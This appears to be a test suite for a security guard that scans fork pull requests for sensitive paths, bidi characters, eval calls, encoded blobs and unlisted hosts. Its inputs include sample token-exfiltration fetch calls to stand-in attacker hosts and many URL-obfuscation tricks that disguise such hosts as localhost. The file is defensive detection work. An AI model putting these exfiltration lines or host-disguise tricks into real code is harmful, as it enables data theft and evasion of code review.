// The guard behind `.github/workflows/external-pr-guard.yml`. See `scripts/external-pr-guard.mjs`.
//
// Most cases here assert that something is *not* reported, which a guard that reports nothing also
// passes (`contributing/test-and-guard-coverage.md` rule 2). So every quiet case is paired with a loud
// one judged by the same function on the same input shape, and the orchestration tests count the writes
// a run makes rather than only checking the ones it should not.
import { describe, it, expect } from 'vitest'
import { readFileSync } from 'fs'
import { join, dirname } from 'path'
import { fileURLToPath } from 'url'
import {
  CONTEXT,
  LABEL,
  classify,
  decide,
  globToRegExp,
  htmlCode,
  run,
  scanAddedLines,
  hostsIn,
  UNREAD,
} from '../external-pr-guard.mjs'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..')
const CONFIG = JSON.parse(readFileSync(join(ROOT, '.github/sensitive-paths.json'), 'utf8'))

describe('globToRegExp', () => {
  it('keeps * inside one segment and lets ** cross segments, including zero of them', () => {
    expect(globToRegExp('scripts/*.mjs').test('scripts/a.mjs')).toBe(true)
    expect(globToRegExp('scripts/*.mjs').test('scripts/lib/a.mjs')).toBe(false)
    expect(globToRegExp('**/Dockerfile').test('Dockerfile')).toBe(true)
    expect(globToRegExp('**/Dockerfile').test('playground/Dockerfile')).toBe(true)
    expect(globToRegExp('**/Dockerfile').test('playground/Dockerfile.bak')).toBe(false)
    expect(globToRegExp('.github/**').test('.github/workflows/ci.yml')).toBe(true)
  })

  it('lets ** cross a newline inside a file name', () => {
    expect(globToRegExp('packages/ios-agent/bin/**').test('packages/ios-agent/bin/touch\nhelper')).toBe(true)
  })

  it('matches case-insensitively, because a macOS checkout reads .Claude/ as .claude/', () => {
    expect(globToRegExp('.claude/**').test('.Claude/settings.json')).toBe(true)
    expect(globToRegExp('lefthook.yml').test('LEFTHOOK.yml')).toBe(true)
  })

  it('treats regex metacharacters in a path literally', () => {
    expect(globToRegExp('pnpm-lock.yaml').test('pnpm-lockxyaml')).toBe(false)
    expect(globToRegExp('pnpm-lock.yaml').test('pnpm-lock.yaml')).toBe(true)
  })

  it('expands {a,b}', () => {
    const re = globToRegExp('packages/{ios-agent,android-agent}/bin/**')
    expect(re.test('packages/ios-agent/bin/touch-helper')).toBe(true)
    expect(re.test('packages/android-agent/bin/x.jar')).toBe(true)
    expect(re.test('packages/cli/bin/tapflow.js')).toBe(false)
  })
})

describe('classify against the shipped list', () => {
  const files = (...names) => names.map((filename) => ({ filename }))

  it('blocks a prebuilt binary together with its record — the shape of #1344', () => {
    const c = classify(files(
      'packages/ios-agent/bin/guest-helper',
      'packages/ios-agent/guest-helper-shipped.json',
      'packages/ios-agent/AGENTS.md',
      'packages/ios-agent/src/GuestHelper.ts',
    ), CONFIG)
    expect(c.block).toEqual(['packages/ios-agent/bin/guest-helper', 'packages/ios-agent/guest-helper-shipped.json'])
    expect(c.flag).toEqual(['packages/ios-agent/AGENTS.md'])
  })

  it('blocks every committed-binary package and the uidump record, and only flags the CLI\'s own bin', () => {
    const c = classify(files(
      'packages/android-agent/bin/scrcpy-server.jar',
      'packages/audiotap-helper/bin/audiotap-helper.app/Contents/MacOS/audiotap-helper',
      'packages/ios-agent/bin/TapflowNetFilter.app/Contents/Info.plist',
      'packages/android-agent/bin/tapflow-uidump.source-sha256',
      'packages/ios-agent/ios-netfilter/shipped.json',
      'packages/ios-agent/nethook-shipped.json',
      'packages/cli/bin/postinstall.js',
      'packages/ios-agent/build-guest-helper.sh',
      'packages/android-agent/scripts/build-uidump.sh',
      'packages/ios-agent/ios-netfilter/build.sh',
      'packages/android-agent/scripts/download-scrcpy-server.mjs',
    ), CONFIG)
    expect(c.block).toHaveLength(6)
    expect(c.flag).toEqual([
      'packages/android-agent/scripts/build-uidump.sh',
      'packages/android-agent/scripts/download-scrcpy-server.mjs',
      'packages/cli/bin/postinstall.js',
      'packages/ios-agent/build-guest-helper.sh',
      'packages/ios-agent/ios-netfilter/build.sh',
    ])
  })

  it('flags workflow, agent, install and lockfile paths, and leaves ordinary source alone', () => {
    const c = classify(files(
      '.github/workflows/ci.yml',
      '.claude/hooks/pr-merge-guard.sh',
      'packages/relay/package.json',
      'docs/.npmrc',
      'pnpm-lock.yaml',
      'packages/relay/.gitattributes',
      'Dockerfile',
      'scripts/check-changeset.mjs',
      'packages/relay/src/RelayServer.ts',
      'docs/guide/index.md',
    ), CONFIG)
    expect(c.block).toEqual([])
    expect(c.flag).toEqual([
      '.claude/hooks/pr-merge-guard.sh',
      '.github/workflows/ci.yml',
      'Dockerfile',
      'docs/.npmrc',
      'packages/relay/.gitattributes',
      'packages/relay/package.json',
      'pnpm-lock.yaml',
      'scripts/check-changeset.mjs',
    ])
  })

  it('ignores scripts/__tests__ for flag, but ignore never lifts a block', () => {
    const quiet = classify(files('scripts/__tests__/fsCopy.test.mjs'), CONFIG)
    expect(quiet).toEqual({ block: [], flag: [] })
    const loud = classify(files('scripts/__tests__/fsCopy.test.mjs'), { block: ['scripts/__tests__/**'], flag: [], ignore: ['scripts/__tests__/**'] })
    expect(loud.block).toEqual(['scripts/__tests__/fsCopy.test.mjs'])
  })

  it('judges the path a rename came from, so moving a file out of a sensitive path is still seen', () => {
    const moved = classify([{ filename: 'scripts/__tests__/x.mjs', previous_filename: 'scripts/check-changeset.mjs' }], CONFIG)
    expect(moved.flag).toEqual(['scripts/check-changeset.mjs'])
    const out = classify([{ filename: 'packages/ios-agent/helper', previous_filename: 'packages/ios-agent/bin/touch-helper' }], CONFIG)
    expect(out.block).toEqual(['packages/ios-agent/bin/touch-helper'])
  })
})

describe('scanAddedLines', () => {
  const diff = (path, ...added) => [
    `diff --git a/${path} b/${path}`,
    `--- a/${path}`,
    `+++ b/${path}`,
    '@@ -10,2 +10,3 @@ ctx',
    ' unchanged',
    ...added.map((l) => `+${l}`),
    '-removed \u202E line',
    '',
  ].join('\n')

  it('finds a bidi control on an added line, with its new-file line number', () => {
    const r = scanAddedLines(diff('src/a.ts', 'ok', 'const isAdmin = "user\u202E \u2066// admin\u2069"'))
    expect(r.bidi).toEqual([{ file: 'src/a.ts', line: 12 }])
    expect(r.zeroWidth).toEqual([])
  })

  it('reports zero-width separately from bidi', () => {
    const r = scanAddedLines(diff('src/b.ts', 'const k = "a\u200Bb"'))
    expect(r.zeroWidth).toEqual([{ file: 'src/b.ts', line: 11 }])
    expect(r.bidi).toEqual([])
  })

  it('does not report a removed or context line — paired with the added case above', () => {
    const r = scanAddedLines(diff('src/c.ts', 'plain'))
    expect(r).toEqual({ bidi: [], zeroWidth: [], binary: [], evalish: [], encoded: [], hosts: [] })
  })

  it('reads an added line whose content starts with "++ " as content, not as a file header', () => {
    const d = [
      'diff --git a/src/e.ts b/src/e.ts',
      '--- a/src/e.ts',
      '+++ b/src/e.ts',
      '@@ -1,1 +1,3 @@',
      ' keep',
      '+++ i; /* \u202E */',
      '+-- not a header either',
      'diff --git a/src/f.ts b/src/f.ts',
      '--- a/src/f.ts',
      '+++ b/src/f.ts',
      '@@ -0,0 +1,1 @@',
      '+x\u2066y',
      '',
    ].join('\n')
    expect(scanAddedLines(d).bidi).toEqual([{ file: 'src/e.ts', line: 2 }, { file: 'src/f.ts', line: 1 }])
  })

  it('ends a hunk on its counts when it removes lines, so the next file is read with its own name', () => {
    const d = [
      'diff --git a/src/h.ts b/src/h.ts',
      '--- a/src/h.ts',
      '+++ b/src/h.ts',
      '@@ -1,2 +0,0 @@',
      '-gone',
      '-gone too',
      'diff --git a/src/i.ts b/src/i.ts',
      '--- a/src/i.ts',
      '+++ b/src/i.ts',
      '@@ -0,0 +1 @@',
      '+x\u202Ey',
      '\\ No newline at end of file',
      '',
    ].join('\n')
    expect(scanAddedLines(d).bidi).toEqual([{ file: 'src/i.ts', line: 1 }])
  })

  it('lists a file git shows only as "Binary files differ", since its content was never scanned', () => {
    const d = [
      'diff --git a/src/u.ts b/src/u.ts',
      'new file mode 100644',
      'index 0000000..e69de29',
      'Binary files /dev/null and b/src/u.ts differ',
      'diff --git a/docs/public/shot.png b/docs/public/shot.png',
      'Binary files a/docs/public/shot.png and b/docs/public/shot.png differ',
      '',
    ].join('\n')
    expect(scanAddedLines(d).binary).toEqual(['src/u.ts'])
  })

  it('skips a deleted binary and a quoted media name, and keeps a name containing " and " whole', () => {
    const d = [
      'Binary files a/docs/old.png and /dev/null differ',
      'Binary files /dev/null and "b/\\354\\212\\244.png" differ',
      'Binary files a/x and y.bin and b/x and y.bin differ',
      '',
    ].join('\n')
    expect(scanAddedLines(d).binary).toEqual(['x and y.bin'])
  })

  it('treats tag characters and variation selectors outside the BMP as invisible', () => {
    expect(scanAddedLines(diff('src/t.ts', '// \u{E0049}\u{E0067}')).zeroWidth).toEqual([{ file: 'src/t.ts', line: 11 }])
    expect(scanAddedLines(diff('src/t.ts', 'x\u{E0100}')).zeroWidth).toHaveLength(1)
  })

  it('treats LRM, RLM and ALM as invisible characters to review', () => {
    expect(scanAddedLines(diff('src/g.ts', 'a\u200Fb')).zeroWidth).toEqual([{ file: 'src/g.ts', line: 11 }])
  })

  it('flags code evaluation in source, and not the same words in prose', () => {
    for (const l of ['const f = eval(src)', 'return new Function("a", body)', 'vm.runInNewContext(code)', '(0, eval)(s)', 'eval?.(s)', 'Function("return this")()', 'const { runInThisContext } = require("vm")', 'new vm.Script(src)']) {
      expect(scanAddedLines(diff('src/x.ts', l)).evalish, l).toEqual([{ file: 'src/x.ts', line: 11 }])
    }
    for (const f of ['build.gradle.kts', 'theme/Layout.vue', 'index.html']) expect(scanAddedLines(diff(f, 'eval(x)')).evalish, f).toHaveLength(1)
    expect(scanAddedLines(diff('docs/x.md', 'never call eval(input)')).evalish).toEqual([])
    expect(scanAddedLines(diff('src/x.ts', 'const evaluate = (x) => x')).evalish).toEqual([])
  })

  it('flags a long encoded string in any file, and not an integrity hash or a SHA-256', () => {
    expect(scanAddedLines(diff('src/p.ts', `const p = "${'QUJD'.repeat(26)}"`)).encoded).toEqual([{ file: 'src/p.ts', line: 11 }])
    expect(scanAddedLines(diff('data/p.json', `"${'ab12'.repeat(21)}"`)).encoded).toHaveLength(1)
    const integrity = 'integrity: sha512-pKvURIxJVi2CgRXROh/M6pJ/UrTVRZKX+LQ+QtqJI4vBNibkPcs43bCCSIkn7JBPtCBXRDmD6IWFF51QVRr+Yg=='
    const sha256 = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
    expect(scanAddedLines(diff('pnpm-lock.yaml', integrity, sha256)).encoded).toEqual([])
  })

  it('flags a URL to a host outside allowedHosts, in source only, with the host named', () => {
    const r = scanAddedLines(diff('src/h.ts', 'fetch("https://collect.attacker.io/x?d=" + token)', 'new WebSocket(`wss://Relay.Evil.net:443`)'), CONFIG)
    expect(r.hosts).toEqual([
      { file: 'src/h.ts', line: 11, host: 'collect.attacker.io' },
      { file: 'src/h.ts', line: 12, host: 'relay.evil.net' },
    ])
    expect(scanAddedLines(diff('docs/h.md', 'see https://collect.attacker.io'), CONFIG).hosts).toEqual([])
  })

  it('lets listed hosts through, and only them: a wildcard covers subdomains, not look-alikes', () => {
    const ok = ['http://127.0.0.2:9', '/^https:\\/\\/tapflow\\.dev\\//', 'http://[::1]:4000', 'if (location.protocol === "https:") x', '`https://${host}/x`', 'fetch("http://localhost:4000/x", { method })', 'http://localhost:4000', 'http://LOCALHOST', 'http://127.0.0.1', 'http://192.168.0.9:4000', 'http://10.0.0.2', 'https://relay.example.com', 'https://www.tapflow.dev/x', 'http://x.invalid', '`http://localhost:${port}/x`', 'http://example.com.']
    expect(scanAddedLines(diff('src/ok.ts', ...ok), CONFIG).hosts).toEqual([])
    const bad = ['https://example.com.attacker.io', 'https://www.tapflow.dev.evil.io', 'https://notexample.com', 'https://raw.githubusercontent.com/x', 'http://192.169.0.1',
      // A download from anyone's repository is the shape worth a look, so github.com is not listed.
      'https://github.com/someone/x/releases/download/v1/a.zip']
    expect(scanAddedLines(diff('src/bad.ts', ...bad), CONFIG).hosts.map((h) => h.host)).toEqual([
      'example.com.attacker.io', 'www.tapflow.dev.evil.io', 'notexample.com', 'raw.githubusercontent.com', '192.169.0.1', 'github.com',
    ])
  })

  // Each one read as an allowed host before the authority was parsed the way a URL parser does.
  it('names the host a URL parser would connect to, not an allowed prefix of it', () => {
    const tricks = [
      ['https://localhost@evil.io/x', 'evil.io'],
      ['https://user:pw@evil.io', 'evil.io'],
      ['https://10.evil.io', '10.evil.io'],
      ['https://192.168.evil.io', '192.168.evil.io'],
      ['https://localhost\u0435vil.io', 'xn--localhostvil-0ck.io'],
      ['https://example.com\u3002evil.io', 'example.com.evil.io'],
      ['https:\\\\evil.io', 'evil.io'],
      // The parser takes any number of slashes, and the host after the last `@` even past a quote.
      ['fetch("https:evil.io")', 'evil.io'],
      ['fetch("https:/evil.io")', 'evil.io'],
      ['"https://localhost\'@evil.io"', 'evil.io'],
      ['"https://localhost\u00a0@evil.io"', 'evil.io'],
      ['"https://localhost\t.evil.io"', 'localhost.evil.io'],
      // Escapes are decoded first: `fetch` gets the string after them.
      ['"https:\\/\\/evil.io"', 'evil.io'],
      ['"https://localhost\\x40evil.io"', 'evil.io'],
      ['"https://localhost\\t.evil.io"', 'localhost.evil.io'],
      ['HTTPS://EVIL.IO', 'evil.io'],
      // Every escape a program would decode, not a chosen few.
      ["fetch('https://localhost\\'@evil.io/x')", 'evil.io'],
      ['"https://localhost\\n@evil.io"', 'evil.io'],
      ['"https://localhost\\u{0040}evil.io"', 'evil.io'],
      ['"https://localhost\\100evil.io"', 'evil.io'],
      ['"https\\x3a//evil.io"', 'evil.io'],
      ['"\\x68ttps://evil.io"', 'evil.io'],
      ['"https://localhost @evil.io"', 'evil.io'],
      ['fetch("https://a_b.evil.io/x")', 'a_b.evil.io'],
      ['`http://evil.io:${port}/x`', 'evil.io'],
    ]
    const r = scanAddedLines(diff('src/t.ts', ...tricks.map(([l]) => l)), CONFIG)
    expect(r.hosts.map((h) => h.host)).toEqual(tricks.map(([, h]) => h))
  })

  // CodeRabbit on #1374: each a URL that reached an outside host while reading as an allowed one.
  it('reads escapes as JavaScript does, and markup as a browser does', () => {
    // `\X2f` is not an escape: the host is `localhostx2fevil.io`. `\x2F` is, and leaves `localhost`.
    expect(hostsIn('fetch("https://localhost\\X2fevil.io/x")')).toContain('localhostx2fevil.io')
    expect(hostsIn('fetch("https://localhost\\x2Fevil.io/x")')).toEqual(['localhost'])
    // In an HTML attribute `\` is literal and parsed as `/`: the browser loads collect.attacker.io.
    const tag = '<script src="https://collect.attacker.io\\@localhost/x.js">'
    expect(hostsIn(tag, { markup: true })).toContain('collect.attacker.io')
    expect(scanAddedLines(diff('docs/.vitepress/theme/x.vue', tag), CONFIG).hosts.map((h) => h.host)).toEqual(['collect.attacker.io'])
    // Raw is read only in markup: in JS this regex literal is about tapflow.dev, not a host `tapflow`.
    expect(hostsIn('/^https:\\/\\/tapflow\\.dev\\//')).toEqual(['tapflow.dev'])
  })

  it('judges every host the parser accepts, and parses through template placeholders', () => {
    expect(hostsIn('fetch("https://*.evil.io/x")')).toEqual(['*.evil.io'])
    expect(scanAddedLines(diff('src/w.ts', 'fetch("https://*.example.com/x")'), CONFIG).hosts.map((h) => h.host)).toEqual(['*.example.com'])
    expect(hostsIn("fetch(`https://localhost'@evil.io:${port}/x`)")).toContain('evil.io')
    expect(hostsIn('fetch(`http://[2001:db8::1]:${port}/x`)')).toEqual(['[2001:db8::1]'])
    expect(hostsIn('`https://${sub}.evil.io/x`')).toEqual(['0.evil.io'])
  })

  it('an oversized line is unread even when its scheme is spelled with escapes', () => {
    expect(hostsIn(`${' '.repeat(8200)}"\\x68ttps://evil.io"`)).toEqual([UNREAD])
  })

  it('finds the extension of a git-quoted path', () => {
    const d = ['diff --git "a/src/caf\\303\\251.ts" "b/src/caf\\303\\251.ts"', '--- "a/src/caf\\303\\251.ts"', '+++ "b/src/caf\\303\\251.ts"', '@@ -0,0 +1 @@', '+eval(x)', ''].join('\n')
    expect(scanAddedLines(d).evalish).toHaveLength(1)
  })

  // Unbounded, one line of quotes after `https://` cost 42 s per 256k and could time out the job that
  // judges every open PR. Past a bound the line is flagged, never passed.
  it('bounds the work on hostile lines, and flags what it would not read', () => {
    const t0 = performance.now()
    expect(hostsIn(`https://${'"'.repeat(2_000_000)}`)).toEqual([UNREAD])
    expect(hostsIn(`https://x${'"'.repeat(100)}`)).toEqual([UNREAD])
    expect(hostsIn('https://x '.repeat(17))).toEqual([UNREAD])
    expect(performance.now() - t0).toBeLessThan(1000)
    // Paired: the same shapes under the bounds are read.
    expect(hostsIn(`https://x${'"'.repeat(10)}`)).toEqual(['x'])
    expect(hostsIn('https://x '.repeat(3))).toEqual(['x'])
    expect(scanAddedLines(diff('src/l.ts', `"https://localhost/${'a'.repeat(9000)}"`), CONFIG).hosts.map((h) => h.host)).toEqual([UNREAD])
  })

  it('with no allow list, every host is unlisted — the list is what quiets them', () => {
    expect(scanAddedLines(diff('src/h.ts', 'http://localhost')).hosts).toEqual([{ file: 'src/h.ts', line: 11, host: 'localhost' }])
  })

  it('reads CRLF diffs', () => {
    const r = scanAddedLines(diff('src/d.ts', 'x\u202Ey').replaceAll('\n', '\r\n'))
    expect(r.bidi).toEqual([{ file: 'src/d.ts', line: 11 }])
  })
})

describe('decide', () => {
  const base = { isFork: true, classification: { block: [], flag: [] }, unicode: { bidi: [], zeroWidth: [], binary: [] }, truncated: false, diffUnavailable: false, impostor: false, cfg: 'abc1234' }

  it('a same-repo PR gets success, so a missing status means "not scanned yet"', () => {
    expect(decide({ ...base, isFork: false })).toEqual({ state: 'success', description: 'not a fork PR · cfg:abc1234', label: false })
  })

  it('a clean fork PR is success without the label', () => {
    expect(decide(base)).toEqual({ state: 'success', description: 'no sensitive paths · cfg:abc1234', label: false })
  })

  it('flag-only is success with the label', () => {
    const d = decide({ ...base, classification: { block: [], flag: ['a', 'b'] } })
    expect(d).toEqual({ state: 'success', description: 'review: 2 sensitive path(s) · cfg:abc1234', label: true })
  })

  it.each([
    ['blocked path', { classification: { block: ['x'], flag: [] } }, 'blocked: prebuilt binary or record changed'],
    ['bidi', { unicode: { bidi: [{ file: 'a', line: 1 }], zeroWidth: [], binary: [] } }, 'blocked: bidi control characters'],
    ['truncated list', { truncated: true }, 'blocked: file list incomplete'],
    ['impostor check', { impostor: true }, `blocked: a check named ${CONTEXT} that this guard did not post`],
  ])('fails on a %s', (_, over, reason) => {
    const d = decide({ ...base, ...over })
    expect(d.state).toBe('failure')
    expect(d.description).toBe(`${reason} · cfg:abc1234`)
    expect(d.label).toBe(true)
  })

  it('an unreadable diff fails, since a bidi character could sit in the part nobody read', () => {
    expect(decide({ ...base, diffUnavailable: true })).toEqual({ state: 'failure', description: 'blocked: diff could not be scanned · cfg:abc1234', label: true })
  })

  it('a file git would not diff as text is flagged with the count', () => {
    expect(decide({ ...base, unicode: { ...base.unicode, binary: ['src/u.ts'] } })).toEqual({ state: 'success', description: 'review: 1 unscanned binary file(s) · cfg:abc1234', label: true })
  })

  it('an invisible character is flagged, never a quiet success', () => {
    expect(decide({ ...base, unicode: { bidi: [], zeroWidth: [{ file: 'a', line: 1 }], binary: [] } })).toEqual({ state: 'success', description: 'review: invisible characters · cfg:abc1234', label: true })
  })

  it('code signals flag the PR without failing it, and count hosts once each', () => {
    const at = (n) => Array.from({ length: n }, (_, i) => ({ file: 'a', line: i }))
    const d = decide({ ...base, unicode: { ...base.unicode, evalish: at(1), encoded: at(2), hosts: [{ file: 'a', line: 1, host: 'x.io' }, { file: 'b', line: 2, host: 'x.io' }, { file: 'b', line: 3, host: 'y.io' }] } })
    expect(d).toEqual({ state: 'success', description: 'review: code evaluation, long encoded string, 2 unlisted host(s) · cfg:abc1234', label: true })
  })

  it('keeps every description within the status API limit of 140 characters', () => {
    const d = decide({ ...base, classification: { block: ['x'], flag: [] }, truncated: true, impostor: true })
    expect(d.description.length).toBeLessThanOrEqual(140)
  })
})

describe('htmlCode', () => {
  it('neutralises markup and line breaks a filename can carry', () => {
    const s = htmlCode('a\n::stop-commands::x</code><b>`|')
    expect(s).not.toContain('\n')
    expect(s).not.toContain('</code><b>')
    expect(s.startsWith('<code>')).toBe(true)
    expect(s.endsWith('</code>')).toBe(true)
  })

  it('leaves no markdown or invisible character to render', () => {
    const s = htmlCode('[See approval](https://x.y) **b** ![i](https://a/b.png) \u202E~|@_\\')
    expect(s.slice('<code>'.length, -'</code>'.length)).toMatch(/^[A-Za-z0-9 ./&#;\\-]*$/)
    expect(s).toContain('\\u202e')
  })
})

// A fake `gh` over an in-memory repository. Each call is recorded so a test can count writes.
// `files` and `diffs` are keyed by PR number, and answer for the PR's own head; `bySha` overrides them
// for a specific head, so a test can give two heads of one PR different contents.
function fakeGh({ prs, files = {}, diffs = {}, checkRuns = {}, statuses = {}, headAfterRead = {}, bySha = {} }) {
  const calls = []
  const reads = {}
  const gh = (args) => {
    calls.push(args)
    const path = args.find((a) => a.startsWith('repos/'))
    const method = args.includes('--method') ? args[args.indexOf('--method') + 1] : 'GET'
    let m
    if (method === 'GET' && /\/pulls\?state=open/.test(path)) return prs.map((p) => JSON.stringify(p)).join('\n')
    if (method === 'GET' && (m = path.match(/\/compare\/(\w+)\.\.\.(\w+)$/))) {
      const pr = prs.find((p) => p.head.sha === m[2] || headAfterRead[p.number] === m[2])
      const own = bySha[m[2]] ?? { files: files[pr?.number], diff: diffs[pr?.number] }
      if (args.includes('Accept: application/vnd.github.diff')) {
        if (own.diff instanceof Error) throw own.diff
        return own.diff ?? ''
      }
      return (own.files ?? []).map((f) => JSON.stringify(f)).join('\n')
    }
    if (method === 'GET' && (m = path.match(/\/pulls\/(\d+)$/))) {
      const pr = prs.find((p) => String(p.number) === m[1])
      reads[m[1]] = (reads[m[1]] ?? 0) + 1
      const head = reads[m[1]] > 1 && headAfterRead[m[1]] ? headAfterRead[m[1]] : pr.head.sha
      return JSON.stringify({ ...pr, head: { ...pr.head, sha: head } })
    }
    if (method === 'GET' && (m = path.match(/\/commits\/(\w+)\/check-runs/))) return JSON.stringify({ total_count: checkRuns[m[1]] ?? 0 })
    if (method === 'GET' && (m = path.match(/\/commits\/(\w+)\/statuses/))) return (statuses[m[1]] ?? []).map((s) => JSON.stringify(s)).join('\n')
    if (method === 'POST' || method === 'DELETE') return '{}'
    throw new Error(`unexpected gh call: ${args.join(' ')}`)
  }
  const writes = () => calls.filter((a) => a.includes('POST') || a.includes('DELETE'))
  return { gh, calls, writes }
}

const REPO = 'owner/repo'
const fork = (number, sha, extra = {}) => ({ number, base: { sha: 'base0' }, head: { sha, repo: { full_name: 'someone/repo' } }, labels: [], changed_files: 1, ...extra })
const own = (number, sha) => ({ number, base: { sha: 'base0' }, head: { sha, repo: { full_name: REPO } }, labels: [], changed_files: 1 })
const statusWrite = (w) => w.find((a) => a.some((x) => x.includes('/statuses/')))
const field = (args, name) => args.find((a) => a.startsWith(`${name}=`))?.slice(name.length + 1)

describe('run', () => {
  const opts = (gh, extra = {}) => ({ gh, repo: REPO, config: CONFIG, cfg: 'abc1234', ...extra })

  it('posts failure and adds the label for a blocked fork PR, label first', () => {
    const f = fakeGh({ prs: [fork(7, 'aaa', { changed_files: 1 })], files: { 7: [{ filename: 'packages/ios-agent/bin/touch-helper' }] } })
    run(opts(f.gh))
    const w = f.writes()
    expect(w).toHaveLength(2)
    expect(w[0].some((a) => a.includes('/issues/7/labels'))).toBe(true)
    const s = statusWrite(w)
    expect(s.some((a) => a.includes('/statuses/aaa'))).toBe(true)
    expect(field(s, 'state')).toBe('failure')
    expect(field(s, 'context')).toBe(CONTEXT)
  })

  it('posts success on a same-repo PR without scanning it', () => {
    const f = fakeGh({ prs: [own(8, 'bbb')] })
    run(opts(f.gh))
    expect(f.calls.some((a) => a.some((x) => x.includes('/files')))).toBe(false)
    expect(field(statusWrite(f.writes()), 'state')).toBe('success')
  })

  it('treats a PR whose head repo is gone as a fork', () => {
    const f = fakeGh({ prs: [{ ...fork(9, 'ccc'), head: { sha: 'ccc', repo: null } }], files: { 9: [{ filename: '.github/workflows/ci.yml' }] } })
    run(opts(f.gh))
    expect(field(statusWrite(f.writes()), 'description')).toMatch(/^review: 1 sensitive/)
  })

  it('writes nothing when the head moved while it was being judged — paired with the write above', () => {
    const f = fakeGh({ prs: [fork(10, 'ddd')], files: { 10: [{ filename: 'packages/ios-agent/bin/touch-helper' }] }, headAfterRead: { 10: 'eee' } })
    run(opts(f.gh))
    expect(f.writes()).toEqual([])
  })

  it('skips the write only when its own latest status says the same thing', () => {
    const same = { context: CONTEXT, state: 'success', description: 'no sensitive paths · cfg:abc1234', creator: { login: 'github-actions[bot]' } }
    const quiet = fakeGh({ prs: [fork(11, 'fff')], files: { 11: [{ filename: 'src/a.ts' }] }, statuses: { fff: [same] } })
    run(opts(quiet.gh))
    expect(quiet.writes()).toEqual([])

    // A new list version changes the description, so the same SHA is judged again.
    const loud = fakeGh({ prs: [fork(11, 'fff')], files: { 11: [{ filename: 'src/a.ts' }] }, statuses: { fff: [same] } })
    run(opts(loud.gh, { cfg: 'zzz9999' }))
    expect(loud.writes()).toHaveLength(1)

    // A status with the same text from someone else is not ours to trust.
    const forged = fakeGh({ prs: [fork(11, 'fff')], files: { 11: [{ filename: 'src/a.ts' }] }, statuses: { fff: [{ ...same, creator: { login: 'mallory' } }] } })
    run(opts(forged.gh))
    expect(forged.writes()).toHaveLength(1)
  })

  it('fails a PR whose file list came back shorter than changed_files', () => {
    const f = fakeGh({ prs: [fork(12, 'ggg', { changed_files: 3001 })], files: { 12: [{ filename: 'src/a.ts' }] } })
    run(opts(f.gh))
    expect(field(statusWrite(f.writes()), 'description')).toMatch(/^blocked: file list incomplete/)
  })

  it('fails a PR carrying a check run that impersonates the guard', () => {
    const f = fakeGh({ prs: [fork(13, 'hhh')], files: { 13: [{ filename: 'src/a.ts' }] }, checkRuns: { hhh: 1 } })
    run(opts(f.gh))
    expect(field(statusWrite(f.writes()), 'state')).toBe('failure')
  })

  it('fails a PR whose diff cannot be fetched instead of passing it', () => {
    const f = fakeGh({ prs: [fork(14, 'iii')], files: { 14: [{ filename: 'src/a.ts' }] }, diffs: { 14: new Error('HTTP 406: diff too large') } })
    run(opts(f.gh))
    expect(field(statusWrite(f.writes()), 'description')).toMatch(/^blocked: diff could not be scanned/)
  })

  it('removes a stale label once the PR is clean, and never touches a same-repo PR\'s labels', () => {
    const f = fakeGh({ prs: [fork(15, 'jjj', { labels: [{ name: LABEL }] }), { ...own(16, 'kkk'), labels: [{ name: LABEL }] }], files: { 15: [{ filename: 'src/a.ts' }] } })
    run(opts(f.gh))
    const w = f.writes()
    expect(w.filter((a) => a.includes('DELETE'))).toHaveLength(1)
    expect(w.find((a) => a.includes('DELETE')).some((x) => x.includes('/issues/15/labels/'))).toBe(true)
  })

  it('with an event SHA, judges only the PR at that head', () => {
    const f = fakeGh({ prs: [fork(17, 'lll'), fork(18, 'mmm')], files: { 17: [{ filename: 'src/a.ts' }], 18: [{ filename: 'src/a.ts' }] } })
    run(opts(f.gh, { eventHeadSha: 'mmm' }))
    const s = f.writes().filter((a) => a.some((x) => x.includes('/statuses/')))
    expect(s).toHaveLength(1)
    expect(s[0].some((x) => x.includes('/statuses/mmm'))).toBe(true)
  })

  it('judges the files of the SHA it posts to, not whatever the PR shows at the moment of the read', () => {
    // The PR's list and diff endpoints would answer for clean head B mid-run; the compare of A does not.
    const f = fakeGh({ prs: [fork(20, 'aaa')], bySha: { aaa: { files: [{ filename: 'packages/ios-agent/bin/touch-helper' }] }, bbb: { files: [{ filename: 'src/a.ts' }] } } })
    run(opts(f.gh))
    expect(f.calls.some((a) => a.some((x) => x === 'repos/owner/repo/compare/base0...aaa'))).toBe(true)
    expect(f.calls.some((a) => a.some((x) => /\/pulls\/\d+\/files/.test(x)))).toBe(false)
    expect(field(statusWrite(f.writes()), 'state')).toBe('failure')
  })

  it('restores a missing label even when its status is already up to date', () => {
    const same = { context: CONTEXT, state: 'success', description: 'review: 1 sensitive path(s) · cfg:abc1234', creator: { login: 'github-actions[bot]' } }
    const f = fakeGh({ prs: [fork(21, 'ooo')], files: { 21: [{ filename: '.github/workflows/ci.yml' }] }, statuses: { ooo: [same] } })
    run(opts(f.gh))
    const w = f.writes()
    expect(w).toHaveLength(1)
    expect(w[0].some((x) => x.includes('/issues/21/labels'))).toBe(true)
  })

  it('passes the allow list to the scan and names each unlisted host in the summary', () => {
    const d = ['diff --git a/src/a.ts b/src/a.ts', '--- a/src/a.ts', '+++ b/src/a.ts', '@@ -0,0 +1,2 @@', '+fetch("https://drop.attacker.io/</code>")', '+fetch("http://localhost:4000")', ''].join('\n')
    const f = fakeGh({ prs: [fork(22, 'ppp')], files: { 22: [{ filename: 'src/a.ts' }] }, diffs: { 22: d } })
    const report = run(opts(f.gh))
    expect(field(statusWrite(f.writes()), 'description')).toBe('review: 1 unlisted host(s) · cfg:abc1234')
    expect(report).toContain('unlisted host <code>drop.attacker.io</code>')
    expect(report).not.toContain('localhost')
  })

  it('returns a summary whose PR-derived text cannot break out of its markup', () => {
    const f = fakeGh({ prs: [fork(19, 'nnn')], files: { 19: [{ filename: '.github/x\n::stop-commands::y' }] } })
    const report = run(opts(f.gh))
    expect(report).not.toMatch(/\n::stop-commands::/)
    expect(report).toContain('#19')
  })
})

// The workflow is where this guard's safety lives: the script above is only as safe as the trigger that
// runs it. Text checks, so they are a floor against an honest edit, not a fence against a determined
// one (`contributing/test-and-guard-coverage.md` rule 3) — the fence is that main is protected.
describe('external-pr-guard.yml', () => {
  const WF = readFileSync(join(ROOT, '.github/workflows/external-pr-guard.yml'), 'utf8')
  const code = WF.split('\n').filter((l) => !l.trimStart().startsWith('#')).join('\n')

